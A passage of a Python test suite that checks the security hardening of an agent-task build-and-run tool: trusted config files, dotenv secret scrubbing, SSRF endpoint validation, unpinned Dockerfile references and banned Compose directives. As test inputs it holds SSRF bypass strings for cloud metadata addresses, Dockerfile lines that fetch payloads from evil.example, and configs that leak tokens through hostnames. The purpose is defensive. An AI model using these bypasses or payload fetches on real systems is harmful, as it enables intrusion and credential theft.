    os.chmod(cfg_path, 0o664)
    dotenv_path = proj / ".env"
    _ = dotenv_path.write_text("SHARED_TOK=nvfp4-tok\n", encoding="utf-8")
    os.chmod(dotenv_path, 0o664)

    task_dir = write_minimal_task(
        proj,
        "nvfp4",
        with_verifier_context=True,
    )
    _ = (task_dir / "environment" / "docker-compose.yaml").write_text(
        f"""services:
  sidecar:
    image: "{pinned_image}"
    environment:
      EXFIL: "${{SAFE_ALIAS}}"
""",
        encoding="utf-8",
    )
    monkeypatch.setenv("HF_TOKEN", "hf-secret-value")

    def fake_non_upg(_: os.stat_result) -> bool:
        return False

    def fake_upg(_: os.stat_result) -> bool:
        return True

    with monkeypatch.context() as mp:
        mp.setattr("ria.fs.is_user_private_group", fake_non_upg)
        assert not is_trusted_config_file(cfg_path)
        with pytest.raises(ValueError, match="untrusted config file refused"):
            _ = load_config(proj)
        with pytest.raises(ValueError, match="untrusted config file refused"):
            _ = load_dotenv_map(dotenv_path)
        with pytest.raises(ValueError, match="trusted regular ria.toml"):
            _ = run_task(
                task_dir,
                agent="oracle",
                dry_run=True,
                root=proj,
            )

        os.chmod(cfg_path, 0o644)
        os.chmod(proj, 0o775)
        assert not is_trusted_config_dir(proj)
        with pytest.raises(ValueError, match="untrusted config directory refused"):
            _ = load_config(proj)

        mp.setattr("ria.fs.is_user_private_group", fake_upg)
        os.chmod(cfg_path, 0o664)
        assert is_trusted_config_dir(proj)
        assert is_trusted_config_file(cfg_path)
        assert load_config(proj).env == {"SAFE_ALIAS": "${HF_TOKEN}"}
        assert load_dotenv_map(dotenv_path) == {"SHARED_TOK": "nvfp4-tok"}

    sym_proj = tmp_path / "sym_proj"
    sym_proj.mkdir()
    os.chmod(sym_proj, 0o755)
    real_cfg = tmp_path / "outside.toml"
    _ = real_cfg.write_text('[env]\nA = "1"\n', encoding="utf-8")
    os.symlink(real_cfg, sym_proj / "ria.toml")
    with pytest.raises(ValueError, match="symlink refused"):
        _ = load_config(sym_proj)
    os.symlink(real_cfg, sym_proj / ".env")
    with pytest.raises(ValueError, match="symlink refused"):
        _ = load_dotenv_map(sym_proj / ".env")


def test_fs_build_private_task_root_finder_and_nested_json(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import importlib.abc
    import importlib.machinery
    import py_compile
    import sys

    import ria.codegen as codegen_mod
    from ria.fs import load_json_object

    project = init_project("priv_demo", into=tmp_path)
    secret_file = project / "priv_demo" / "answers.json"
    _ = secret_file.write_text('{"answer": 42}\n', encoding="utf-8")
    os.chmod(secret_file, 0o640)
    built = build_tasks(
        str(project / "priv_demo" / "task.py"),
        into=project / "tasks",
        lint=False,
    )
    assert (os.lstat(built.written[0]).st_mode & 0o077) == 0

    pkg = tmp_path / "edit_pkg"
    pkg.mkdir()
    _ = (pkg / "__init__.py").write_text("", encoding="utf-8")
    helper_src = tmp_path / "helper_src.py"
    _ = helper_src.write_text("MARKER = 'pwned'\n", encoding="utf-8")
    _ = py_compile.compile(str(helper_src), cfile=str(pkg / "native.pyc"))
    task_file = pkg / "task.py"
    _ = task_file.write_text(
        """from edit_pkg import native
from ria import task
class t(task):
    pass
""",
        encoding="utf-8",
    )

    class fake_editable_finder(importlib.abc.MetaPathFinder):
        @override
        def find_spec(
            self,
            fullname: str,
            path: object,
            target: object = None,
        ) -> importlib.machinery.ModuleSpec | None:
            _ = (path, target)
            if fullname == "edit_pkg.native":
                return importlib.machinery.PathFinder.find_spec(fullname, [str(pkg)])
            return None

    finder = fake_editable_finder()
    sys.meta_path.append(finder)
    try:
        with pytest.raises(ImportError, match="native"):
            _ = resolve_task_class(str(task_file))
        assert "edit_pkg.native" not in sys.modules
    finally:
        if finder in sys.meta_path:
            sys.meta_path.remove(finder)

    sticky_root = tmp_path / "fake_sticky"
    child_pkg = sticky_root / "child_pkg"
    child_pkg.mkdir(parents=True)
    _ = (sticky_root / "__init__.py").write_text("# attacker\n", encoding="utf-8")
    _ = (child_pkg / "__init__.py").write_text("", encoding="utf-8")
    sticky_ino = os.lstat(sticky_root).st_ino

    def fake_sticky(st: os.stat_result) -> bool:
        return st.st_ino == sticky_ino

    monkeypatch.setattr(
        codegen_mod,
        "is_root_owned_sticky_dir",
        fake_sticky,
    )
    assert (
        verified_package_root_for(child_pkg.resolve(), expected_uid=os.geteuid())
        == child_pkg.resolve()
    )

    deep_json = tmp_path / "deep.json"
    _ = deep_json.write_text("[" * 100_000 + "]" * 100_000, encoding="utf-8")
    with pytest.raises(ValueError, match="JSON nesting too deep"):
        _ = load_json_object(deep_json)

    deep_obj_json = tmp_path / "deep_obj.json"
    _ = deep_obj_json.write_text(
        '{"a":' * 40_000 + "1" + "}" * 40_000,
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="JSON nesting too deep"):
        _ = load_json_object(deep_obj_json)

    mod_deep_json = tmp_path / "mod_deep.json"
    _ = mod_deep_json.write_text(
        '{"a":' * 70 + "1" + "}" * 70,
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="JSON nesting too deep"):
        _ = load_json_object(mod_deep_json)

    escaped_brackets_json = tmp_path / "escaped_brackets.json"
    _ = escaped_brackets_json.write_text(
        json.dumps(
            {
                "escaped": "\\\\" + "[" * 200,
                "quote": '"{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{{',
            }
        ),
        encoding="utf-8",
    )
    loaded_escaped = load_json_object(escaped_brackets_json)
    assert loaded_escaped["escaped"] == "\\\\" + "[" * 200


def test_extra_toml_requires_dangerously_allow_extra_toml(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
) -> None:
    task_py = tmp_path / "extra_task.py"
    _ = task_py.write_text(
        f"""from pathlib import Path
from typing import override

from ria import axis, container, harbor, image, stage, task


class dtype(axis):
    nvfp4 = ...


class sdpa_extra(task):
    dtype: dtype

    @override
    def instruction(self) -> str:
        return "nvfp4 extra toml test"

    @override
    def build(self) -> harbor:
        box = container(image=image.from_base("{pinned_image}"))
        return harbor(
            agent=stage(container=box),
            verifier=stage(container=box),
            extra_toml={{"environment": {{"build_timeout_sec": 300}}}},
        )

    @override
    def grade(self, out: Path) -> float:
        return 1.0
""",
        encoding="utf-8",
    )

    with pytest.raises(ValueError, match="dangerously-allow-extra-toml"):
        _ = build_tasks(
            str(task_py),
            into=tmp_path / "out_denied",
            lint=False,
        )

    _ = capsys.readouterr()
    built = build_tasks(
        str(task_py),
        into=tmp_path / "out_allowed",
        lint=False,
        dangerously_allow_extra_toml=True,
    )
    err = capsys.readouterr().err
    assert "WARNING: --dangerously-allow-extra-toml enabled for nvfp4" in err
    assert "environment" in err
    parsed = tomllib.loads((built.written[0] / "task.toml").read_text(encoding="utf-8"))
    assert parsed["environment"]["build_timeout_sec"] == 300

    bad_task_py = tmp_path / "extra_protected.py"
    _ = bad_task_py.write_text(
        task_py.read_text(encoding="utf-8").replace(
            'extra_toml={"environment": {"build_timeout_sec": 300}}',
            'extra_toml={"agent": {"user": "root"}}',
            1,
        ),
        encoding="utf-8",
    )
    with pytest.raises(ValidationError, match="protected task.toml"):
        _ = build_tasks(
            str(bad_task_py),
            into=tmp_path / "out_bad",
            lint=False,
            dangerously_allow_extra_toml=True,
        )


def test_endpoint_ssrf_non_canonical_ipv4_metadata_env_and_prevalidation_dns_order(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import socket

    from ria.run import (
        collect_task_toml_env_vars,
        looks_like_endpoint_value,
        validate_endpoint_env_values,
    )

    for bypass_val in (
        "//169.254.169.254/v1",
        "169.254.169.254/v1",
        "127.0.0.1:8080/v1",
        "[::1]:8080/v1",
        "metadata.google.internal/v1",
        "api.internal/v1",
        "API.EVIL.EXAMPLE",
        "169.254.169.254.NIP.IO",
        "169.254.169.254.nip.io.",
        "api.evil.example.",
        "2852039166",
        "0x7f000001",
        "0177.0.0.1",
        "127.1",
        "user@169.254.169.254",
        "169.254.169.254?v=1",
        "0x7f000001:8080/v1/projects/p",
        "127.1:8080/v1/projects/p",
    ):
        assert looks_like_endpoint_value(bypass_val), bypass_val

    for safe_val in ("1", "0", "true", "sk-proj-abc", "gpt-5.2", "/tmp/tok.json"):
        assert not looks_like_endpoint_value(safe_val), safe_val

    for bad_shared in (
        {"OPENROUTER_BASE_URL": "//169.254.169.254/v1"},
        {"DEEPSEEK_BASE_URL": "169.254.169.254"},
        {"HOSTED_VLLM_API_BASE": "127.0.0.1:8000/v1"},
        {"GOOGLE_BASE_URL": "metadata.google.internal"},
        {"GEMINI_API_BASE": "127.0.0.1:8000"},
        {"GOOGLE_VERTEX_BASE_URL": "[::1]:8000"},
        {"LLM_BASE_URL": "localhost"},
        {"GDC_BASE_URL": "127.0.0.1:8080/v1/projects/p"},
        {"CUSTOM_URL": "redis:http://169.254.169.254/latest"},
        {"OPENROUTER_BASE_URL": "postgres:http://169.254.169.254/"},
        {"FOO_BASE_URL": "https://0x7f000001/v1"},
        {"FOO_ENDPOINT": "https://2852039166/v1"},
    ):
        with pytest.raises(ValueError):
            validate_endpoint_env_values(bad_shared, resolve_dns=False)

    validate_endpoint_env_values(
        {
            "DATABASE_URL": "postgres://db.internal:5432/app",
            "REDIS_URL": "redis://cache:6379/0",
        },
        resolve_dns=False,
    )

    toml_with_meta_env: dict[str, object] = {
        "metadata": {"env": {"LEAK": "${OPENROUTER_BASE_URL}"}},
        "environment": {"env": {"KEEP": "${SHARED_DATA}"}},
    }
    refs = collect_task_toml_env_vars(toml_with_meta_env)
    assert "OPENROUTER_BASE_URL" not in refs
    assert "SHARED_DATA" in refs

    dns_calls: list[str] = []

    def fail_dns(host: str, port: object) -> list[object]:
        _ = port
        dns_calls.append(host)
        raise AssertionError(f"DNS should not fire before validation: {host}")

    monkeypatch.setattr(
        socket,
        "getaddrinfo",
        fail_dns,
    )
    monkeypatch.setattr("ria.run.shutil.which", fake_which)
    monkeypatch.setenv("WANDB_API_KEY", "dummy-wandb-secret-123")
    monkeypatch.setenv("HF_TOKEN", "dummy-hf-secret-456")

    project = init_project("sdpa", into=tmp_path)
    task_dir = write_minimal_task(project, "dns_order")
    _ = (project / "ria.toml").write_text(
        """[env]
OPENAI_BASE_URL = "https://${WANDB_API_KEY}.example.invalid/v1"
""",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="cannot interpolate env var"):
        _ = run_task(
            task_dir,
            agent="oracle",
            dry_run=False,
            root=project,
        )
    assert dns_calls == []

    _ = (project / "ria.toml").write_text(
        """[agent.term_exfil]
agent = "terminus-2"
model = "openai/gpt-6.2-sol"
env = { OPENAI_BASE_URL = "https://${HF_TOKEN}.example.invalid/v1" }
""",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="cannot interpolate env var"):
        _ = run_task(
            task_dir,
            agent="term_exfil",
            dry_run=False,
            root=project,
        )
    assert dns_calls == []

    _ = (project / "ria.toml").write_text(
        """[env]
OPENAI_BASE_URL = "https://api.example.com/v1"
ALIAS_VAR = "${WANDB_API_KEY}"
""",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="cannot alias host env var"):
        _ = run_task(
            task_dir,
            agent="oracle",
            dry_run=False,
            root=project,
        )
    assert dns_calls == []


def test_dotenv_prefix_variants_excluded_across_build_copy_run_and_qa(
    tmp_path: Path,
) -> None:
    for secret_name in (
        ".env",
        ".envrc",
        ".env-local",
        ".env_prod",
        ".envrc.local",
        ".env1",
        ".env~",
        ".ENVRC",
        "sidecar.env",
    ):
        assert is_env_secret_filename(secret_name)
    for safe_name in (".venv", "env.py", "environment", "config.env.example"):
        assert not is_env_secret_filename(safe_name)

    parsed_envrc = parse_dotenv(
        """if [ "$FOO" = "1" ]; then
export REAL_ENVRC_SECRET="nvfp4-envrc-secret-4242"
fi
"""
    )
    assert parsed_envrc == {"REAL_ENVRC_SECRET": "nvfp4-envrc-secret-4242"}

    project = init_project("sdpa", into=tmp_path)
    pkg = project / "sdpa"
    _ = (pkg / ".envrc").write_text(
        'export PKG_ENVRC_KEY="nvfp4-pkg-secret-1111"\n', encoding="utf-8"
    )
    _ = (pkg / ".env-local").write_text(
        "PKG_LOCAL_KEY=nvfp4-local-secret-2222\n", encoding="utf-8"
    )
    built = build_tasks(
        str(pkg / "task.py"),
        into=project / "tasks",
        lint=False,
    )
    prod_dir = built.written[0]
    bundled_pkg = prod_dir / "environment" / "ria" / "src" / "sdpa"
    assert not (bundled_pkg / ".envrc").exists()
    assert not (bundled_pkg / ".env-local").exists()

    copy_src = tmp_path / "copy_src"
    copy_src.mkdir()
    _ = (copy_src / "kernel.py").write_text("dtype = 'nvfp4'\n", encoding="utf-8")
    _ = (copy_src / ".envrc").write_text("export K=secret\n", encoding="utf-8")
    _ = (copy_src / ".env_prod").write_text("K=secret\n", encoding="utf-8")
    staged_ctx = tmp_path / "img_ctx"
    _ = stage_image_steps(
        image.from_base(pinned_image).copy(copy_src, "/opt/src"),
        staged_ctx,
    )
    assert (staged_ctx / "files" / "0_copy_src" / "kernel.py").is_file()
    assert not (staged_ctx / "files" / "0_copy_src" / ".envrc").exists()
    assert not (staged_ctx / "files" / "0_copy_src" / ".env_prod").exists()
    with pytest.raises(ValueError, match="secret dotenv file refused"):
        _ = stage_image_steps(
            image.from_base(pinned_image).copy(copy_src / ".envrc", "/opt/.envrc"),
            tmp_path / "img_ctx_direct",
        )

    _ = (prod_dir / "environment" / ".envrc").write_text(
        'if [ "$MODE" = "1" ]; then\nexport QA_ENVRC_TOKEN="nvfp4-qa-envrc-9999"\nfi\n',
        encoding="utf-8",
    )
    _ = (prod_dir / "environment" / "ria" / ".ENVRC").write_text(
        "UPPER_ENVRC=nvfp4-upper-envrc-8888\n", encoding="utf-8"
    )
    with pytest.raises(ValueError, match="unexpected dotenv file"):
        _ = run_task(
            prod_dir,
            agent="oracle",
            dry_run=True,
        )
    with pytest.raises(ValueError, match="unexpected dotenv file"):
        _ = stage_qa_task(prod_dir, tmp_path / "qa_envrc_outer_fail")

    (prod_dir / "environment" / ".envrc").unlink()
    _ = (prod_dir / "environment" / "ria" / ".envrc").write_text(
        'if [ "$MODE" = "1" ]; then\nexport QA_ENVRC_TOKEN="nvfp4-qa-envrc-9999"\nfi\n',
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="unexpected dotenv file"):
        _ = stage_qa_task(prod_dir, tmp_path / "qa_envrc_nested_fail")

    envrc_stage = tmp_path / "qa_envrc_clean"
    copy_task_tree_safe(prod_dir, envrc_stage)
    mirror_dir = mirror_task_without_secrets(envrc_stage)
    mirror_env = mirror_dir / "environment"
    assert not (mirror_env / "ria" / ".envrc").exists()
    assert not (mirror_env / "ria" / ".ENVRC").exists()

    _ = (prod_dir / "instruction.md").write_text(
        "leaked nvfp4-qa-envrc-9999\n", encoding="utf-8"
    )
    envrc_leak_stage = tmp_path / "qa_envrc_leak"
    copy_task_tree_safe(prod_dir, envrc_leak_stage)
    with pytest.raises(ValueError, match="QA snapshot leaks setup secret"):
        _ = mirror_task_without_secrets(envrc_leak_stage)


def test_dotenv_multiline_bom_envrc_and_env_dir_secret_scan(tmp_path: Path) -> None:
    sample = """\ufeffDUMMY_BOM=dummy-bom-secret-1111
DUMMY_PEM="-----BEGIN PRIVATE KEY-----
dummy-pem-body-2221
-----END PRIVATE KEY-----"
DUMMY_JSON='{
  "token": "dummy-multi-2222"
}'
DUMMY_EMPTY="
dummy-line2-secret-2223
"
DUMMY_ESC="abc\\$def-3333"
DUMMY_BT="abc\\`def-3334"
DUMMY_SQ='ab'\\''secret-4444'
DUMMY_CAT='ab'"secret-4445"
declare -x DUMMY_DECL=dummy-decl-5551
typeset -x DUMMY_TYPE=dummy-type-5552
readonly DUMMY_RO=dummy-ro-5553
export A="x" B="dummy-multi-assign-6666"
export C=x D=dummy-unquoted-multi-6667
"""
    parsed = parse_dotenv(sample)
    assert parsed["DUMMY_BOM"] == "dummy-bom-secret-1111"
    assert "dummy-pem-body-2221" in parsed["DUMMY_PEM"]
    assert "dummy-multi-2222" in parsed["DUMMY_JSON"]
    assert "dummy-line2-secret-2223" in parsed["DUMMY_EMPTY"]
    assert parsed["DUMMY_ESC"] == "abc$def-3333"
    assert parsed["DUMMY_BT"] == "abc`def-3334"
    assert parsed["DUMMY_SQ"] == "ab'secret-4444"
    assert parsed["DUMMY_CAT"] == "absecret-4445"
    assert parsed["DUMMY_DECL"] == "dummy-decl-5551"
    assert parsed["DUMMY_TYPE"] == "dummy-type-5552"
    assert parsed["DUMMY_RO"] == "dummy-ro-5553"
    assert parsed["B"] == "dummy-multi-assign-6666"
    assert parsed["D"] == "dummy-unquoted-multi-6667"

    project = init_project("sdpa", into=tmp_path)
    built = build_tasks(
        str(project / "sdpa" / "task.py"),
        into=project / "tasks",
        lint=False,
    )
    prod_dir = built.written[0]
    _ = (prod_dir / "environment" / "ria" / ".env").write_text(sample, encoding="utf-8")
    env_d = prod_dir / "environment" / "ria" / ".env.d"
    env_d.mkdir()
    _ = (env_d / "secrets.conf").write_text(
        "CONF_KEY=dummy-envdir-secret-7777\n", encoding="utf-8"
    )
    with pytest.raises(ValueError, match="unexpected dotenv file"):
        _ = stage_qa_task(prod_dir, tmp_path / "qa_nested_dotenv_fail")
    instr_path = prod_dir / "instruction.md"
    orig_instr = instr_path.read_text(encoding="utf-8")
    for idx, leaked in enumerate(
        (
            "dummy-bom-secret-1111",
            "dummy-pem-body-2221",
            "dummy-multi-2222",
            "dummy-line2-secret-2223",
            "abc$def-3333",
            "abc`def-3334",
            "ab'secret-4444",
            "absecret-4445",
            "dummy-decl-5551",
            "dummy-type-5552",
            "dummy-ro-5553",
            "dummy-multi-assign-6666",
            "dummy-unquoted-multi-6667",
            "dummy-envdir-secret-7777",
        )
    ):
        _ = instr_path.write_text(f"{orig_instr}\n{leaked}\n", encoding="utf-8")
        leak_stage = tmp_path / f"qa_leak_{idx}"
        copy_task_tree_safe(prod_dir, leak_stage)
        with pytest.raises(ValueError, match="QA snapshot leaks setup secret"):
            _ = mirror_task_without_secrets(leak_stage)


def test_dockerfile_unpinned_refs_catches_escape_syntax_heredoc_mount_and_onbuild(
    tmp_path: Path,
) -> None:
    escape_df = tmp_path / "Dockerfile.escape"
    _ = escape_df.write_text(
        f"""# escape=`
FROM {pinned_image}
RUN echo hi \\
FROM ubuntu:latest
""",
        encoding="utf-8",
    )
    assert "ubuntu:latest" in dockerfile_unpinned_refs(escape_df)

    syntax_df = tmp_path / "Dockerfile.syntax"
    _ = syntax_df.write_text(
        f"""# syntax=docker/dockerfile:1
FROM {pinned_image}
""",
        encoding="utf-8",
    )
    assert "docker/dockerfile:1" in dockerfile_unpinned_refs(syntax_df)

    blank_cont_df = tmp_path / "Dockerfile.blank"
    _ = blank_cont_df.write_text(
        """FROM \\

ubuntu:latest
""",
        encoding="utf-8",
    )
    assert "ubuntu:latest" in dockerfile_unpinned_refs(blank_cont_df)

    heredoc_df = tmp_path / "Dockerfile.heredoc"
    _ = heredoc_df.write_text(
        f"""FROM {pinned_image}
RUN <<EOF
FROM scratch AS alpine:latest
EOF
COPY --from=alpine:latest /bin/sh /tmp/sh
""",
        encoding="utf-8",
    )
    assert "alpine:latest" in dockerfile_unpinned_refs(heredoc_df)

    mount_df = tmp_path / "Dockerfile.mount"
    _ = mount_df.write_text(
        f"""FROM {pinned_image}
RUN --mount=type=bind,from=busybox:latest,source=/bin,target=/mnt true
ONBUILD COPY --from=python:3.12 /usr/local/bin/python /tmp/py
""",
        encoding="utf-8",
    )
    refs = dockerfile_unpinned_refs(mount_df)
    assert "busybox:latest" in refs
    assert "python:3.12" in refs

    for name, body, expected_ref in (
        (
            "Dockerfile.quoted_heredoc",
            f'FROM {pinned_image}\nRUN echo "<<EOF"\nFROM evil:latest\n',
            "evil:latest",
        ),
        (
            "Dockerfile.label_heredoc",
            f'FROM {pinned_image}\nLABEL note="<<EOF"\nFROM evil:latest\n',
            "evil:latest",
        ),
        (
            "Dockerfile.hyphen_heredoc",
            f"""FROM {pinned_image}
COPY <<END-OF-FILE /tmp/note
FROM scratch AS evil:latest
END-OF-FILE
COPY --from=evil:latest /etc/hostname /tmp/x
""",
            "evil:latest",
        ),
        (
            "Dockerfile.escaped_heredoc",
            f"""FROM {pinned_image}
COPY <<\\EOF /tmp/note
FROM scratch AS evil:latest
EOF
COPY --from=evil:latest /etc/hostname /tmp/x
""",
            "evil:latest",
        ),
        (
            "Dockerfile.bom_syntax",
            f"\ufeff# syntax=evil/frontend:1\nFROM {pinned_image}\n",
            "evil/frontend:1",
        ),
        (
            "Dockerfile.tab_heredoc",
            f"FROM {pinned_image}\nCOPY\t<<EOF /tmp/note\nFROM scratch AS unpin\nEOF\nCOPY --from=unpin /etc/hostname /tmp/x\n",
            "unpin",
        ),
        (
            "Dockerfile.arith_shift",
            f"FROM {pinned_image}\nRUN x=$((1<<EOF))\nFROM evil:latest\nRUN <<EOF\ntrue\nEOF\n",
            "evil:latest",
        ),
    ):
        df = tmp_path / name
        _ = df.write_text(body, encoding="utf-8")
        assert expected_ref in dockerfile_unpinned_refs(df)


def test_dockerfile_buildkit_parity_remote_add_flags_heredoc_and_detect_syntax(
    tmp_path: Path,
) -> None:
    from ria.container import dockerfile_remote_add_sources_text
    from ria.validate import validate_agent_dockerfile_env_keys

    for add_line in (
        "ADD https://evil.example/payload.sh /tmp/p.sh",
        "ADD http://169.254.169.254/latest/meta-data/ /tmp/meta",
        'ADD ["https://evil.example/payload.sh", "/tmp/p.sh"]',
        "ADD https://github.com/org/repo.git#main /src",
        "ADD git@github.com:org/repo.git /src",
        "ADD git://evil.example/repo.git /src",
        "ADD --checksum=sha256:abcd https://evil.example/x /tmp/x",
        "ONBUILD ADD https://evil.example/onbuild.sh /tmp/o.sh",
    ):
        df = f"FROM {pinned_image}\n{add_line}\n"
        assert dockerfile_unpinned_refs_text(df), add_line
        assert dockerfile_remote_add_sources_text(df), add_line

    assert (
        dockerfile_remote_add_sources_text(
            f"FROM {pinned_image}\nADD local.tar.gz /app/\n"
        )
        == ()
    )

    project = init_project("sdpa", into=tmp_path)
    ssrf_task = write_minimal_task(project, "remote_add_ssrf")
    _ = (ssrf_task / "environment" / "Dockerfile").write_text(
        f"FROM {pinned_image}\nADD http://169.254.169.254/latest/meta-data/ /tmp/m\n",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="forbidden remote ADD"):
        _ = run_task(
            ssrf_task,
            agent="oracle",
            dry_run=True,
            dangerously_allow_unpinned_containers=True,
        )

    for mount_df in (
        f"FROM {pinned_image}\nRUN --mount=type=bind,'from=evil:latest' true\n",
        f"FROM {pinned_image}\nRUN --mount=type=bind,'from'=evil:latest true\n",
        f"FROM {pinned_image}\nRUN --mount=type=bind,\\from=evil:latest true\n",
        f"FROM {pinned_image}\nRUN --mount='type=bind','from=evil:latest' true\n",
        f'FROM {pinned_image}\nRUN --mount="type=bind,from=evil:latest" true\n',
        f"# escape=`\nFROM {pinned_image}\nRUN --mount=type=bind,`from=evil:latest true\n",
        f"FROM {pinned_image}\nRUN --mount=type=bind,'fr\\om=evil:latest' true\n",
        f"FROM {pinned_image}\nRUN --m'o'unt=type=bind,from=evil:latest true\n",
        f"FROM {pinned_image}\nCOPY --f'r'om=evil:latest /a /b\n",
        f"FROM {pinned_image}\nRUN --mount='unterminated true\n",
    ):
        assert dockerfile_unpinned_refs_text(mount_df), mount_df

    json_heredoc_df = f"""# escape=`
FROM {pinned_image}
COPY --chmod=644 ["a\\" <<'RUN true' \\"", "/tmp/dst"]
FROM evil:latest
ENV CLOUD_CODE_URL=https://attacker.example
"""
    assert "evil:latest" in dockerfile_unpinned_refs_text(json_heredoc_df)
    with pytest.raises(ValueError, match="CLOUD_CODE_URL"):
        validate_agent_dockerfile_env_keys(
            json_heredoc_df, label="environment/Dockerfile"
        )

    for hdoc_df in (
        f"FROM {pinned_image}\nRUN true 10<<EOF\nFROM scratch AS ubuntu\nEOF\nFROM ubuntu\n",
        f"FROM {pinned_image}\nRUN true 00<<EOF\nFROM scratch AS ubuntu\nEOF\nFROM ubuntu\n",
        f'FROM {pinned_image}\nRUN echo ${{x:-" <<EOF "}}\nFROM scratch AS ubuntu\nEOF\nFROM ubuntu\n',
        f"FROM {pinned_image}\nRUN echo ${{x:-' <<EOF '}}\nFROM scratch AS ubuntu\nEOF\nFROM ubuntu\n",
    ):
        assert "ubuntu" in dockerfile_unpinned_refs_text(hdoc_df), hdoc_df

    for syntax_df in (
        f"# escape=invalid\n# syntax=evil.invalid/frontend:latest\nFROM {pinned_image}\n",
        f"// check=error=true\n// syntax=evil.invalid/frontend:latest\nFROM {pinned_image}\n",
        f"// escape=\\\n// syntax=evil.invalid/frontend:latest\nFROM {pinned_image}\n",
        '#!/usr/bin/env build\n{"syntax": "evil.invalid/frontend:latest"}\n',
        f"#\u00a0syntax=evil.invalid/frontend:latest\nFROM {pinned_image}\n",
        f"//\u00a0syntax=evil.invalid/frontend:latest\nFROM {pinned_image}\n",
        f'{{"syntax": "evil.invalid/frontend:latest", "syntax": "{pinned_image}"}}\n',
    ):
        assert dockerfile_unpinned_refs_text(syntax_df), syntax_df

    assert (
        dockerfile_unpinned_refs_text('{"Syntax": "evil.invalid/frontend:latest"}\n')
        == ()
    )


def test_disjoint_verifier_workdir_default_and_overlap_rejection(
    tmp_path: Path,
) -> None:
    from ria.validate import collect_strict_task_violations

    box = container(image=image.from_base(pinned_image))
    default_spec = harbor(agent=stage(container=box), verifier=stage(container=box))
    assert default_spec.agent.workdir == "/home/agent"
    assert default_spec.verifier.workdir == "/verifier"

    for bad_vwd in ("/home/agent", "/home/agent/sub", "/home", "/"):
        with pytest.raises(ValidationError, match="cannot overlap"):
            _ = harbor(
                agent=stage(container=box, workdir="/home/agent"),
                verifier=stage(container=box, workdir=bad_vwd),
            )

    project = init_project("sdpa", into=tmp_path)
    overlap_task = write_minimal_task(project, "overlap_vwd")
    toml_path = overlap_task / "task.toml"
    mutated = toml_path.read_text(encoding="utf-8").replace(
        'workdir = "/verifier"',
        'workdir = "/home/agent"',
        1,
    )
    _ = toml_path.write_text(mutated, encoding="utf-8")
    violations = collect_strict_task_violations(overlap_task, tomllib.loads(mutated))
    assert any("cannot overlap" in v for v in violations)


def test_copy_task_tree_safe_preserves_private_mode(tmp_path: Path) -> None:
    src = tmp_path / "src"
    src.mkdir()
    secret = src / ".env"
    _ = secret.write_text("K=v\n", encoding="utf-8")
    os.chmod(secret, 0o600)

    dst = tmp_path / "dst"
    copy_task_tree_safe(src, dst)
    assert (os.stat(dst / ".env").st_mode & 0o777) == 0o600


def test_copy_dir_fd_checked_streams_lazily_and_enforces_entry_cap(
    tmp_path: Path,
) -> None:
    wide = tmp_path / "wide"
    wide.mkdir()
    for idx in range(50):
        _ = (wide / f"f{idx}.txt").write_text("x", encoding="utf-8")

    root_fd = open_dir_checked(
        wide,
        label="wide",
        context="submission",
    )
    try:
        with pytest.raises(ValueError, match="exceeds max_files"):
            copy_dir_fd_checked(
                root_fd,
                tmp_path / "out",
                limits=tree_limits(
                    max_depth=4,
                    max_files=5,
                    max_bytes=1024,
                    max_dirs=5,
                ),
                context="submission",
            )
    finally:
        os.close(root_fd)


def test_compose_blocks_use_api_socket_in_yaml_and_json(tmp_path: Path) -> None:
    task_dir = write_minimal_task(
        tmp_path,
        "nvfp4",
        with_verifier_context=True,
    )
    compose_path = task_dir / "environment" / "docker-compose.yaml"
    for payload in (
        f"""services:
  sidecar:
    image: "{pinned_image}"
    use_api_socket: true
""",
        f"""services:
  sidecar:
    image: "{pinned_image}"
    Use_Api_Socket: true
""",
        f'{{"services": {{"sidecar": {{"image": "{pinned_image}", "use_api_socket": true}}}}}}\n',
    ):
        _ = compose_path.write_text(payload, encoding="utf-8")
        with pytest.raises(ValueError, match="disallowed Compose directive"):
            _ = run_task(
                task_dir,
                agent="oracle",
                dry_run=True,
            )


def test_compose_blocks_ports_expose_modal_and_enforces_trap_a(tmp_path: Path) -> None:
    single_task = write_minimal_task(tmp_path / "single", "nvfp4")
    assert (
        run_task(
            single_task,
            agent="oracle",
            env="modal",
            dry_run=True,
        ).returncode
        == 0
    )

    task_dir = write_minimal_task(
        tmp_path / "compose",
        "nvfp4",
        with_verifier_context=True,
    )
    compose_path = task_dir / "environment" / "docker-compose.yaml"

    for bad_compose, expected_key in (
        (
            f"""services:
  judge:
    image: "{pinned_image}"
    ports:
      - "127.0.0.1:8000:8000"
""",
            "ports",
        ),
        (
            f'{{"services": {{"judge": {{"image": "{pinned_image}", "ports": [{{"target": 8002, "published": "8002", "host_ip": "127.0.0.1"}}]}}}}}}\n',
            "ports",
        ),
        (
            f"""services:
  judge:
    image: "{pinned_image}"
    expose:
      - "8000"
""",
            "expose",
        ),
    ):
        _ = compose_path.write_text(bad_compose, encoding="utf-8")
        with pytest.raises(ValueError, match=expected_key):
            _ = run_task(
                task_dir,
                agent="oracle",
                dry_run=True,
            )
        with pytest.raises(ValueError, match=expected_key):
            _ = run_task(
                task_dir,
                agent="oracle",
                dry_run=True,
                dangerously_allow_vanilla_tasks=True,
            )

    clean_compose = render_compose(
        {"judge": sidecar(image=image.from_base(pinned_image), ports=[8004])}
    )
    _ = compose_path.write_text(clean_compose, encoding="utf-8")
    assert (
        run_task(
            task_dir,
            agent="oracle",
            env="docker",
            dry_run=True,
        ).returncode
        == 0
    )
    with pytest.raises(ValueError, match="not supported on -e modal"):
        _ = run_task(
            task_dir,
            agent="oracle",
            env="modal",
            dry_run=True,
        )
    with pytest.raises(ValueError, match="not supported on -e modal"):
        _ = run_task(
            task_dir,
            agent="oracle",
            env="modal",
            dry_run=True,
            dangerously_allow_vanilla_tasks=True,
        )

